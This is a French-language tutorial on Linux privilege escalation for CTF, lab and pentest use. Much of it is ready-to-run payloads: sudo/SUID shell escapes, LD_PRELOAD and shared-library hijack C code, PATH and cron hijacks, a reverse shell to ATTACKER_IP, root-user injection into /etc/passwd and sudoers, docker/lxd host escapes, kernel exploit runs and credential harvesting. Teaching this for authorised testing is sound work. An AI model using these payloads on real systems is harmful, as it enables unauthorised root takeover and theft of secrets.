# Linux Privilege Escalation — Cours Opérationnel (Pratique / CTF / Pentest)

> Objectif : passer d'un accès utilisateur (shell low-priv) à `root` (ou à un autre utilisateur à privilèges) de manière **méthodique**, reproductible, et compréhensible.  
> Public : CTF (HTB/THM/OverTheWire/PG), labs OffSec, pentest interne, audit de hardening.  
> Règle d'or : **l'énumération bat l'exploitation**. 80% des privesc sont des erreurs de config, pas des 0-days.

---

## 0. Mindset & règles d'engagement

### Mindset opérateur (pas script kiddie)
- **Ne lance pas un exploit au hasard.** Observe, formule une hypothèse, vérifie, exploite, stabilise, nettoie.
- **Collecte de preuves** : commandes, sorties, permissions, versions, chemins. Un privesc non reproductible = pas un privesc.
- **Comprends le "pourquoi"** : quel mécanisme donne le privilège ? (SUID, capability, sudo rule, cron root, write sur service, kernel bug).
- **Minimise le bruit** : sur un vrai pentest, évite les exploits kernel instables si une misconfig suffit.
- **OpSec** : historique (`~/.bash_history`), logs, binaires uploadés, cron modifiés. Sur CTF, on s'en fiche un peu; en mission, c'est critique.

### Checklist rapide (les 5 premières minutes)
```bash
id; whoami; hostname; uname -a; cat /etc/os-release
pwd; ls -la; env | sort
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron* 2>/dev/null
ss -tunlp 2>/dev/null || netstat -tunlp 2>/dev/null
```

---

## 1. Schéma global (méthodologie)

```
┌─────────────────────────────────────────────────────────────────────┐
│                        FOOTHOLD (user shell)                        │
│                    www-data / user / svc-account                    │
└───────────────────────────────┬─────────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────────┐
│                    PHASE 1 — ENUMERATION LOCALE                     │
│  whoami/id │ sudo -l │ SUID/SGID │ caps │ cron │ services │ files  │
│  kernel/ver│ env/PATH│ creds │ NFS │ docker/lxd │ processes │ net   │
└───────────────┬───────────────────────────────┬─────────────────────┘
                │                               │
      ┌─────────▼─────────┐           ┌─────────▼─────────┐
      │  MISCONFIGURATION │           │  VULN / VERSION   │
      │ (90% des cas CTF) │           │ (kernel, sudo,    │
      │ sudo, SUID, cron, │           │ pkexec, libs...)  │
      │ writable, creds   │           │                   │
      └─────────┬─────────┘           └─────────┬─────────┘
                │                               │
                └───────────────┬───────────────┘
                                ▼
┌─────────────────────────────────────────────────────────────────────┐
│                    PHASE 2 — EXPLOITATION CIBLEE                    │
│   GTFOBins / abuse de config / hijack / exploit compilé / script   │
└───────────────────────────────┬─────────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────────┐
│                 PHASE 3 — POST-EXPLOIT / STABILISATION              │
│   proof (id, /root/root.txt) │ shell stable │ persistence (lab)    │
│   loot (creds, keys, db) │ pivot │ cleanup                          │
└─────────────────────────────────────────────────────────────────────┘
```

### Arbre de décision (triage)

```
sudo -l montre quelque chose ?
├─ OUI → GTFOBins / abus d'options / env (LD_PRELOAD, PATH) / CVE sudo
└─ NON
   SUID/Capabilities intéressants ?
   ├─ OUI → GTFOBins / binaire custom (strings/ltrace) / cap_setuid
   └─ NON
      Fichiers/cron/services modifiables par moi ?
      ├─ OUI → hijack script/service/PATH/library
      └─ NON
         Creds réutilisables (config, .bash_history, db, backups) ?
         ├─ OUI → su / ssh / sudo avec password trouvé
         └─ NON
            Kernel vieux / sudo/pkexec vulnérable ?
            ├─ OUI → exploit ciblé (dernier recours, risque crash)
            └─ NON → ré-énumérer (process internes, ports locaux, backups cachés)
```

---

## 2. Énumération manuelle (la base)

### 2.1 Système & contexte
```bash
whoami
id                      # uid/gid/groups (docker/lxd/disk/adm = signaux forts)
hostname
uname -a                # kernel
cat /etc/os-release     # distro/version
arch
echo $PATH
env
umask
```

**Pourquoi :** le kernel donne la surface d'exploit; les groupes donnent des vecteurs immédiats (`docker` = root quasi-direct, `disk` = lecture disques, `adm` = logs, `lxd` = container escape).

### 2.2 Utilisateurs, groupes, accès
```bash
cat /etc/passwd
cat /etc/passwd | grep -v nologin | grep -v false
cat /etc/group
ls -la /home/
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "*.pem" 2>/dev/null
ls -la /root/ 2>/dev/null
sudo -l                 # LE premier réflexe
sudo -V | head -2       # version sudo (Baron Samedit etc.)
```

### 2.3 Fichiers sensibles / credentials
```bash
# Historique & configs
cat ~/.bash_history ~/.zsh_history 2>/dev/null
grep -RIn "password\|passwd\|pwd\|secret\|token\|api_key" /var/www /opt /srv /home /etc 2>/dev/null | head
find / -name "*.conf" -o -name "*.config" -o -name "*.xml" -o -name "*.env" -o -name "*.bak" -o -name "*.old" 2>/dev/null

# DB / webapp
ls -la /var/www/html/
cat /var/www/html/config.php 2>/dev/null
cat /var/www/html/wp-config.php 2>/dev/null

# SSH / keys
ls -la ~/.ssh/
cat /etc/ssh/sshd_config 2>/dev/null | grep -v "^#"

# Backups oubliés
ls -la /var/backups/ /opt/ /srv/ /tmp/ /var/tmp/
```

### 2.4 Processus, réseau, services
```bash
ps aux
ps -ef --forest
ss -tunlp
netstat -tunlp 2>/dev/null
cat /etc/crontab
ls -la /etc/cron.* /var/spool/cron/crontabs/ 2>/dev/null
systemctl list-timers --all 2>/dev/null
systemctl list-units --type=service --state=running 2>/dev/null
```

**Signal important :** un service qui écoute sur `127.0.0.1` seulement (mysql, redis, service interne) = souvent credentials dans les configs locales ou port forwarding utile après privesc.

### 2.5 Permissions dangereuses
```bash
# SUID / SGID
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Fichiers world-writable
find / -writable -type f ! -path "/proc/*" ! -path "/sys/*" 2>/dev/null | head
find /etc -writable -type f 2>/dev/null

# Dossiers world-writable dans PATH
echo $PATH | tr ':' '\n' | while read d; do ls -ld "$d" 2>/dev/null; done
```

---

## 3. Vecteurs de privesc (avec schémas, exemples réels, payloads)

### 3.1 Sudo — abus de règles (`sudo -l`)

#### Schéma
```
Utilisateur -> sudo -l -> règle autorisée
                              │
        ┌─────────────────────┼──────────────────────┐
        ▼                     ▼                      ▼
  binaire GTFOBins      script éditable         option/env abusive
  (vim, less, find,     (write sur .sh/.py)     (LD_PRELOAD, env_keep,
   python, tar, nmap)                           SETENV, wildcard)
        │                     │                      │
        └─────────────────────┴──────────────────────┘
                              ▼
                         shell root
```

#### Cas A — GTFOBins direct
Exemple réel (classique HTB/THM/PG) :
```bash
$ sudo -l
User www-data may run the following commands on host:
    (root) NOPASSWD: /usr/bin/vim
```
Exploitation :
```bash
sudo vim -c ':!/bin/sh'
# ou dans vim: :set shell=/bin/sh  puis :shell
```

Autres payloads réels :
```bash
# sudo less
sudo less /etc/hosts
!/bin/sh

# sudo find
sudo find . -exec /bin/sh \; -quit

# sudo awk
sudo awk 'BEGIN {system("/bin/sh")}'

# sudo python3
sudo python3 -c 'import os; os.system("/bin/sh")'

# sudo tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# sudo nmap (anciennes versions interactives)
echo 'os.execute("/bin/sh")' > /tmp/shell.nse
sudo nmap --script=/tmp/shell.nse
# ou mode interactif (nmap < 5.21)
sudo nmap --interactive
nmap> !sh

# sudo perl
sudo perl -e 'exec "/bin/sh";'

# sudo env
sudo env /bin/sh

# sudo ftp
sudo ftp
! /bin/sh

# sudo man
sudo man man
!/bin/sh
```

**Référence :** https://gtfobins.github.io/ (toujours vérifier la version et les options exactes).

#### Cas B — Sudo sur un script/commande modifiable
Exemple réel type HTB (*Nibbles*-style, très fréquent) :
```bash
$ sudo -l
(root) NOPASSWD: /home/user/monitor.sh
$ ls -la /home/user/monitor.sh
-rwxrwxr-x 1 user user 120 May 10  monitor.sh
```
Exploitation :
```bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /home/user/monitor.sh
sudo /home/user/monitor.sh
/tmp/rootbash -p
```
> `-p` préserve l'euid (sinon bash drop les privilèges SUID).

#### Cas C — Wildcard injection (tar, rsync, chown)
Exemple réel classique (THM/PG/HTB) :
```bash
# /etc/crontab ou sudo rule
* * * * * root cd /var/backups && tar -zcf /tmp/backup.tar.gz *
```
Exploitation :
```bash
cd /var/backups
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh shell.sh"
# attendre le cron
ls -la /tmp/rootbash
/tmp/rootbash -p
```

#### Cas D — LD_PRELOAD / LD_LIBRARY_PATH
```bash
$ sudo -l
Matching Defaults entries ... env_keep+=LD_PRELOAD
User user may run the following commands:
    (root) NOPASSWD: /usr/sbin/apache2
```
Exploit :
```c
// /tmp/preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
```
```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/sbin/apache2
```

#### Cas E — CVE sudo (Baron Samedit, CVE-2021-3156)
- **Affecte** : sudo 1.8.2–1.8.31p2, 1.9.0–1.9.5p1 (non patché).
- **Signal** : `sudo -V` donne une version vulnérable; `sudoedit -s '\'` crash avec erreur mémoire (test non destructif sur certaines versions).
- **Plateformes** : vu en labs OffSec/HTB/THM sur machines anciennes.
```bash
sudo -V | head -1
# Si vulnérable, utiliser un PoC adapté à la distro (ex: blasty/CVE-2021-3156, worawit)
# Exemple (compilation sur la cible ou transfert binaire):
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156 && make
./sudo-hax-me-a-sandwich <target-id>
```
> **Prudence** : exploit mémoire = risque de crash. Vérifier la cible exacte (distro/libc).

#### Cas F — sudo + SETENV / chemin relatif
```bash
$ sudo -l
(root) SETENV: NOPASSWD: /usr/bin/python3 /opt/script.py
```
```bash
mkdir -p /tmp/evil
cat > /tmp/evil/os.py << 'PY'
import pty; pty.spawn('/bin/bash')
PY
sudo PYTHONPATH=/tmp/evil /usr/bin/python3 /opt/script.py
```

---

### 3.2 SUID / SGID — binaires avec bit élevé

#### Schéma
```
binaire avec bit S (s'exécute avec l'UID du propriétaire, souvent root)
        │
        ├─ binaire standard connu (GTFOBins) ──> shell/lecture/écriture root
        ├─ binaire custom / inconnu ──> strings/ltrace/strace/Ghidra
        │        ├─ appelle une commande sans chemin absolu ("cp" pas "/bin/cp")
        │        ├─ utilise une lib writable (RPATH/RUNPATH)
        │        └─ buffer overflow / logic flaw
        └─ binaire "safe" mais version vulnérable
```

#### Énumération
```bash
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null
# Comparer avec GTFOBins: https://gtfobins.github.io/#+suid
```

#### Cas A — SUID GTFOBins
```bash
# SUID sur find
find . -exec /bin/sh -p \; -quit

# SUID sur bash (rare mais vu en labs)
./bash -p

# SUID sur python
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'

# SUID sur cp (écrire dans /etc/passwd)
# SUID sur base64 (lire /etc/shadow)
base64 /etc/shadow | base64 -d

# SUID sur vim
vim -c ':py3 import os; os.execl("/bin/sh","sh","-pc","reset; exec sh -p")'
```

#### Cas B — SUID custom : PATH hijack (binaire appelle une commande relative)
Exemple réel type HTB (*PwnKit*-less custom bins, très fréquent) :
```bash
$ ls -la /usr/local/bin/backup
-rwsr-xr-x 1 root root 16784 ... /usr/local/bin/backup
$ strings /usr/local/bin/backup | head
...
system("tar -czf /tmp/backup.tar.gz /var/www")
...
```
Le binaire appelle `tar` sans chemin absolu.
```bash
cd /tmp
cat > tar << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
chmod +x tar
export PATH=/tmp:$PATH
/usr/local/bin/backup
/tmp/rootbash -p
```

#### Cas C — SUID custom : shared object hijack
```bash
strace /usr/local/bin/vuln 2>&1 | grep -i "no such file"
# ex: open("/home/user/.config/libcalc.so", O_RDONLY) = -1 ENOENT
```
Si le binaire cherche une .so dans un dossier writable :
```c
// libcalc.c
#include <stdio.h>
#include <stdlib.h>
static void inject() __attribute__((constructor));
void inject() {
    setuid(0); setgid(0);
    system("/bin/bash -p");
}
```
```bash
gcc -shared -fPIC -o /home/user/.config/libcalc.so libcalc.c
/usr/local/bin/vuln
```

#### Cas D — SUID sur `env` / `systemctl` / `pkexec` versions vulnérables
Voir sections CVE dédiées (PwnKit, etc.).

**Exemple réel HTB *Lame* (ancien mais pédagogique)** : `nmap` SUID en mode interactif permettait `!sh` en root. Sur des machines modernes, cherchez plutôt les capabilities ou sudo rules.

---

### 3.3 Linux Capabilities (souvent oublié, très puissant)

#### Énumération
```bash
getcap -r / 2>/dev/null
```

#### Capabilities critiques
| Capability | Impact |
|---|---|
| `cap_setuid+ep` | Changer UID → root shell |
| `cap_dac_read_search+ep` | Lire n'importe quel fichier (shadow, id_rsa) |
| `cap_dac_override+ep` | Écrire/lire en ignorant permissions |
| `cap_sys_admin+ep` | Quasi root (mount, etc.) |
| `cap_net_bind_service+ep` | Bind port <1024 (moins direct) |

#### Cas A — `cap_setuid` sur python/perl/node/ruby (réel HTB *Cap*)
Exemple réel : **HTB Cap** — `/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip`
```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
Autres :
```bash
# perl
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

# node
node -e 'process.setuid(0); require("child_process").spawn("/bin/sh",{stdio:[0,1,2]})'

# ruby
ruby -e 'Process::Sys.setuid(0); exec "/bin/sh"'
```

#### Cas B — `cap_dac_read_search` sur tar
```bash
# Lire /etc/shadow sans être root
tar -czf /tmp/shadow.tar.gz /etc/shadow
tar -xf /tmp/shadow.tar.gz -C /tmp
cat /tmp/etc/shadow
# Puis crack offline avec john/hashcat
```

#### Cas C — `cap_dac_override` sur vim/python
```bash
# Écrire dans /etc/passwd pour ajouter un user root
python3 -c "open('/etc/passwd','a').write('pwned:$1$salt$hash:0:0::/root:/bin/bash\n')"
```

---

### 3.4 Cron jobs / systemd timers / tâches planifiées

#### Schéma
```
root exécute périodiquement un script/binaire
        │
        ├─ script writable par nous ──> injecter payload
        ├─ script dans dossier writable ──> remplacer
        ├─ wildcard dans la commande ──> injection (tar/rsync)
        ├─ PATH relatif dans script ──> hijack commande
        └─ dépendance/lib/import writable ──> hijack
```

#### Énumération
```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/
crontab -l
ls -la /var/spool/cron/crontabs/ 2>/dev/null
systemctl list-timers --all
grep -RIn "" /etc/cron* 2>/dev/null
# Surveiller les processus en temps réel (pspy)
./pspy64
```

**Outil clé : `pspy`** — voit les processus lancés par d'autres users/cron sans root. Indispensable quand le cron n'est pas dans `/etc/crontab`.

#### Cas A — Script cron writable
```bash
$ cat /etc/crontab
* * * * * root /opt/cleanup.sh
$ ls -la /opt/cleanup.sh
-rwxrwxrwx 1 root root 55 ... /opt/cleanup.sh
```
```bash
cat > /opt/cleanup.sh << 'SH'
#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
SH
# listener: nc -lvnp 4444
```
Ou payload silencieux :
```bash
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/cleanup.sh
```

#### Cas B — Cron + wildcard (tar) 
(Payload déjà montré en 3.1 Cas C — même logique.)

#### Cas C — PATH dans crontab
```bash
# /etc/crontab
PATH=/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin
* * * * * root backup.sh
```
Si `/home/user` est writable et avant `/usr/bin` :
```bash
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rb && chmod +s /tmp/rb' > /home/user/backup.sh
chmod +x /home/user/backup.sh
```

#### Cas D — systemd timer / service writable
```bash
systemctl list-timers --all
cat /etc/systemd/system/backup.service
ls -la /etc/systemd/system/backup.service
```
Si writable :
```ini
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash'
```
Puis attendre le timer (ou si on peut `sudo systemctl start ...`).

**Exemples réels plateformes :** cron hijack très présent sur THM (Linux PrivEsc room), HTB (*Bashed* avait un cron/script web, *Cronos* nom évocateur), PG Practice (nombreuses boxes "Cronos-like").

---

### 3.5 PATH hijacking & commandes relatives

#### Schéma
```
Script SUID / sudo / cron appelle:  "service apache2 restart"
                                     (pas /usr/sbin/service)
                        │
                        ▼
              shell cherche dans $PATH (de gauche à droite)
                        │
         ┌──────────────┴──────────────┐
         ▼                             ▼
   /tmp/service (nous)           /usr/sbin/service (légitime)
   TROUVÉ EN PREMIER  ✓          jamais atteint
```

#### Exploitation
```bash
# 1. Identifier une commande appelée sans chemin absolu
strings /usr/local/bin/suid-binary
ltrace /usr/local/bin/suid-binary 2>&1 | grep -v "lib"

# 2. Créer le faux binaire
mkdir -p /tmp/evil
cat > /tmp/evil/service << 'SH'
#!/bin/bash
/bin/bash -p
SH
chmod +x /tmp/evil/service

# 3. Préfixer PATH
export PATH=/tmp/evil:$PATH
/usr/local/bin/suid-binary
```

> Attention : certains binaires sudo réinitialisent `PATH` via `secure_path`. Vérifier avec `sudo -l` (affiche `secure_path`).

---

### 3.6 NFS — `no_root_squash`

#### Schéma
```
Serveur NFS exporte /srv/share avec no_root_squash
        │
        ▼
Sur ta machine attaquante (root local): mount le share
        │
        ▼
Créer un binaire SUID root DANS le share
        │
        ▼
Revenir sur la cible: exécuter le binaire SUID → root
```

#### Énumération (sur la cible)
```bash
cat /etc/exports
# /srv/share  *(rw,no_root_squash)
showmount -e 127.0.0.1
```

#### Exploitation (depuis attaquant)
```bash
# Attaquant (root sur sa propre machine)
mkdir -p /mnt/nfs
mount -t nfs TARGET:/srv/share /mnt/nfs
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash

# Cible
/srv/share/bash -p
```

**Exemple réel :** classique THM Linux PrivEsc, présent dans des labs OffSec/PG.

---

### 3.7 Fichiers sensibles modifiables (`/etc/passwd`, `/etc/shadow`, sudoers)

#### /etc/passwd writable
```bash
ls -la /etc/passwd
# Si writable:
# Générer un hash
openssl passwd -1 -salt pwn pwned123
# $1$pwn$...
echo 'pwned:$1$pwn$V6m3y1qKzP7xQ1m8mQw8p0:0:0:root:/root:/bin/bash' >> /etc/passwd
su pwned
# mot de passe: pwned123
```

#### /etc/shadow lisible
```bash
ls -la /etc/shadow
# Si lisible: extraire hash root et cracker
# echo 'root:$6$...' > /tmp/hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hash.txt
# ou hashcat -m 1800 (sha512crypt) / -m 500 (md5crypt)
```

#### sudoers writable / sudoers.d writable
```bash
find /etc/sudoers* -writable 2>/dev/null
# Si possible:
echo 'user ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/user
sudo -i
```

---

### 3.8 Credentials, réutilisation, fichiers de config

C'est le vecteur "pas sexy mais réel" le plus fréquent en pentest.

#### Où chercher
```bash
# Web
grep -RIn "DB_PASS\|DB_PASSWORD\|password" /var/www 2>/dev/null | head
cat /var/www/html/wp-config.php 2>/dev/null
cat /var/www/html/.env 2>/dev/null

# Services
cat /etc/mysql/debian.cnf 2>/dev/null
ls -la /var/lib/mysql/ 2>/dev/null
cat /opt/*/*.conf 2>/dev/null

# Historique / notes
cat ~/.bash_history ~/.mysql_history ~/.nano_history 2>/dev/null
find / -name "*.txt" -o -name "*.md" -o -name "note*" 2>/dev/null | grep -v /proc | head

# Mails
ls -la /var/mail/ /var/spool/mail/
cat /var/mail/* 2>/dev/null

# Process cmdline (mots de passe en args!)
ps auxww
cat /proc/*/cmdline 2>/dev/null | tr '\0' ' ' | grep pass
```

#### Exploitation
```bash
# Tester le mot de passe trouvé sur les users locaux
su root
su otheruser
ssh otheruser@localhost
# Password spraying local: même mdp sur tous les comptes
```

**Exemples réels :**
- **HTB *Bashed*** : pas un creds-privesc direct, mais énum web -> shell; puis sudo sur script.
- **THM *LinPrivEsc* / *Overpass*** : creds dans configs/histoire.
- **PG/HTB fréquent** : mot de passe DB réutilisé pour `su root`.

---

### 3.9 Docker / LXD / groupes dangereux

#### Schéma
```
User membre du groupe docker/lxd/disk/adm
        │
        ├─ docker ──> monter / host dans conteneur ──> root sur host
        ├─ lxd/lxc ──> conteneur privilégié ──> root sur host
        ├─ disk ──> lire /dev/sda directement (shadow, clés)
        └─ adm ──> lire logs (creds, tokens)
```

#### Docker (quasi-root immédiat)
```bash
id
# uid=1000(user) gid=1000(user) groups=1000(user),999(docker)

docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# ou
docker run -v /:/mnt --rm -it ubuntu bash -c 'cp /bin/bash /mnt/tmp/rb && chmod +s /mnt/tmp/rb'
# sur host:
/tmp/rb -p
```

Si pas d'image dispo :
```bash
docker images
docker ps -a
```

#### LXD/LXC
```bash
id  # groupe lxd
# Sur attaquant: préparer une image alpine
# git clone https://github.com/saghul/lxd-alpine-builder.git
# build alpine image -> alpine-v3.x-....tar.gz

# Sur cible:
lxc image import ./alpine.tar.gz --alias myimage
lxc init myimage ignite -c security.privileged=true
lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
lxc start ignite
lxc exec ignite /bin/sh
# dans le container: /mnt/root est le / du host
cat /mnt/root/etc/shadow
```

#### Groupe `disk`
```bash
id  # groupe disk
lsblk
debugfs /dev/sda1
# debugfs: cat /etc/shadow
# ou
df -h
# lire directement avec debugfs les fichiers sensibles
```

#### Groupe `adm`
```bash
find /var/log -readable -type f 2>/dev/null | head
grep -RIn "password" /var/log 2>/dev/null | head
```

**Exemples réels :** docker group privesc très fréquent (HTB *TheNotebook*-adjacent contexts, THM rooms, PG). LXD classique THM Linux PrivEsc.

---

### 3.10 Kernel exploits (dernier recours contrôlé)

#### Schéma
```
uname -r / /etc/os-release -> identifier kernel + distro
        │
        ▼
searchsploit / recherche CVE ciblée (PAS "linux kernel exploit" générique)
        │
        ▼
vérifier prérequis (version exacte, config, gcc dispo, arch)
        │
        ▼
compiler sur machine similaire OU transférer binaire statique
        │
        ▼
exécuter (risque crash) -> root
```

> **Règle** : kernel exploit = dernier recours. Sur un pentest réel, un crash kernel = incident. Sur CTF, faire un snapshot mental et y aller.

#### Énumération
```bash
uname -a
cat /etc/os-release
cat /proc/version
lsmod
gcc --version 2>/dev/null
which cc gcc clang 2>/dev/null
```

#### Exploits réels majeurs (à connaître)

| CVE / Nom | Versions impactées (approx.) | Notes | Réf |
|---|---|---|---|
| **Dirty COW** (CVE-2016-5195) | Kernel 2.x - 4.8 (avant patch) | Race condition sur COW, écrit fichier read-only. Stable mais vieux. | dirtycow.ninja |
| **Dirty Pipe** (CVE-2022-0847) | 5.8 <= kernel < 5.16.11 / <5.15.25 / <5.10.102 | Écrase des pages dans des fichiers read-only via pipes. Très fiable. | PoC: Arinerron/CVE-2022-0847 |
| **PwnKit** (CVE-2021-4034) | pkexec (polkit) toutes distros depuis ~2009 jusqu'au patch | Pas kernel, mais privesc local universel. Très vu en CTF. | arthepsy/CVE-2021-4034, berdav |
| **GameOverlayFS** (CVE-2023-2640 / CVE-2023-32629) | Ubuntu spécifiques (OverlayFS) | "GameOver(lay)" Ubuntu privesc. | PoC g1vi |
| **Netfilter** (CVE-2022-25636 / CVE-2023-32233) | kernels récents selon versions | Plus complexe, nécessite conditions. | — |
| **Baron Samedit** (CVE-2021-3156) | sudo (pas kernel) | Heap overflow sudo. | voir 3.1 |
| **Polkit** (CVE-2021-3560) | polkit non patché | Auth bypass via dbus timing. | — |
| **DirtyCred** (CVE-2022-0847 era / CVE-2022-2588) | selon CVE | Échange d'objets cred. | — |

#### Exemple : Dirty Pipe (CVE-2022-0847) — réel et fréquent
```bash
uname -r
# 5.13.0-37-generic  -> vulnérable
# Transférer/Compiler le PoC
gcc exploit.c -o exploit
./exploit
# Variante courante: overwrite /etc/passwd pour injecter un root user
```
PoC public (référence) : https://github.com/Arinerron/CVE-2022-0847 (adapté /etc/passwd).

#### Exemple : PwnKit (CVE-2021-4034) — le plus vu en labs
```bash
# Vérifier présence
which pkexec
ls -la /usr/bin/pkexec
# SUID root ? vulnérable si non patché

# PoC (exemple berdav)
gcc cve-2021-4034.c -o pwnkit
./pwnkit
# root shell
```
Aussi disponible en python/sh selon environnement. Références : Qualys advisory, PoC publics.

#### Exemple : Dirty COW (legacy, HTB/THM anciennes)
```bash
# Variante "dirty" (ajoute user firefart dans /etc/passwd)
gcc -pthread dirty.c -o dirty -lcrypt
./dirty
su firefart
# password: firefart (selon PoC)
```

> **Plateformes** : DirtyCow/DirtyPipe/PwnKit reviennent constamment sur HTB/THM/PG/OffSec labs (ex: machines avec vieux Ubuntu 16.04/18.04, kernels non patchés). Toujours confirmer la version avant.

---

### 3.11 Services locaux, ports internes & forwarding

#### Énumération
```bash
ss -tunlp
netstat -ano 2>/dev/null
curl -s http://127.0.0.1:8080/
ps aux | grep root
```

#### Intérêt
- MySQL/Redis/Postgres local sans auth → lecture/écriture données, parfois RCE.
- Panel web interne (root) → upload shell / RCE.
- Service custom root sur socket/port local.

#### Port forwarding (si besoin depuis ton host)
```bash
# ssh local forward
ssh -L 8080:127.0.0.1:8080 user@target

# chisel (quand pas de SSH)
# attaquant: ./chisel server -p 9001 --reverse
# cible:     ./chisel client ATTACKER:9001 R:8080:127.0.0.1:8080
```

**Exemples réels :** HTB *Curling* avait des services internes; beaucoup de boxes PG ont MySQL root local avec creds dans config web.

---

### 3.12 Exploitation de binaires custom / ingénierie inverse légère

Quand tu trouves un SUID custom ou un sudo sur binaire inconnu :

```bash
file /usr/local/bin/mystery
strings /usr/local/bin/mystery
ltrace /usr/local/bin/mystery
strace /usr/local/bin/mystery
ldd /usr/local/bin/mystery
```

Chercher :
- `system()`, `popen()`, `exec()` avec commande relative
- chemins de fichiers hardcodés mais writables
- lecture d'un fichier que tu contrôles
- injection via arguments/env

Exemple réel type HTB :
```bash
$ strings /opt/backup
/usr/bin/tar -czf /tmp/backup.tar.gz /home/user/*
# appelle tar en absolu mais utilise wildcard dans un dossier contrôlé -> voir wildcard
# ou appelle sans absolu -> PATH hijack
```

---

### 3.13 Conteneurs / environnements restreints (rbash, restricted shell)

Parfois le "privesc" est d'abord une évasion de shell restreint.

```bash
# Détection
echo $SHELL
echo $0
# rbash ?

# Évasions classiques
ssh user@host -t "bash --noprofile"
ssh user@host -t "/bin/sh"
python3 -c 'import pty; pty.spawn("/bin/bash")'
echo os.system('/bin/bash')
# via vi/vim/less/man/ftp: !/bin/sh
# via tar/checkpoint
```

Stabiliser un shell :
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 40 cols 160
```

---

## 4. Cas réels par plateforme (carte mentale)

> Noms de machines/rooms publics utilisés comme **références d'entraînement** (pas de write-up complet reproduit ici).

### HackTheBox (Linux, patterns fréquents)
| Machine | Vecteur typique (privesc) | Leçon |
|---|---|---|
| Lame | nmap SUID (vieux) / distcc (foothold) | toujours vérifier versions/SUID legacy |
| Bashed | sudo sur script (impersonation) / cron web | sudo -l + scripts web |
| Shocker | sudo perl / shellshock (selon chemin) | GTFOBins sudo |
| Nibbles | sudo script modifiable (monitor.sh) | fichier writable + sudo |
| Cap | capability `cap_setuid` sur python3 | `getcap -r /` |
| Knife | sudo knife (exec ruby) | GTFOBins |
| Cronos | cron + web config | énum cron/config |
| Jarvis | systemctl sudo / SUID custom | GTFOBins + binaire custom |
| OpenAdmin | creds réutilisées / clés SSH | loot config + pivot user |
| Remote | service/creds (Umbraco) -> privesc local | énum interne |
| Admirer | sudo SETENV / python lib hijack | PYTHONPATH hijack |
| Tabby | lxd group | groupe dangereux |
| Valentine | Dirty COW (kernel) | kernel vieux |
| Blocky | creds dans jar/config | creds reuse |

### TryHackMe (rooms)
| Room | Focus |
|---|---|
| Linux PrivEsc | parcours complet (SUID, sudo, cron, PATH, NFS, capabilities) |
| Lin Priv Esc | énum structurée |
| Linux Privilege Escalation (THM) | scénarios guidés |
| Overpass / Overpass 2 | creds, cron |
| Skynet | cron / wildcards |
| Kenobi | NFS no_root_squash, SUID PATH |
| Daily Bugle / autres | web->creds->sudo |
| Wonderland | PATH/capabilities/python hijack (selon chemin) |

### OverTheWire
- **Bandit** : bases Linux (permissions, SUID, cron, PATH) — excellent pour fondamentaux.
- **Narnia/Behemoth** : binaire/SUID overflow (plus exploitation binaire).

### Proving Grounds (OffSec) / VulnHub
- Beaucoup de boxes "classiques" : sudo misconfig, cron writable, kernel vieux, creds réutilisées, SUID custom.
- Pattern PG récurrent : `sudo -l` -> GTFOBins ou script modifiable.

### OffSec labs / OSCP-like mindset
- Priorité : **misconfig > creds > sudo/SUID > kernel**.
- Documenter chaque essai : ce qui a été testé, pourquoi ça ne marche pas, prochaine hypothèse.

---

## 5. Outils (quand l'énumération manuelle ne suffit pas)

> Les outils accélèrent. Ils ne remplacent pas la compréhension. Sur un OSCP-style exam, certains sont restreints; l'énum manuelle doit rester ta base.

### 5.1 Énumération automatique

| Outil | Usage | Commande type |
|---|---|---|
| **linpeas.sh** | Enum complète, colore les trouvailles probables | `curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh \| sh` ou transfert local |
| **LinEnum.sh** | Enum classique, lisible | `./LinEnum.sh -t` |
| **linux-smart-enumeration (lse.sh)** | Enum par niveaux (0/1/2) | `./lse.sh -l 1` |
| **pspy** | Voir cron/process sans root | `./pspy64` |
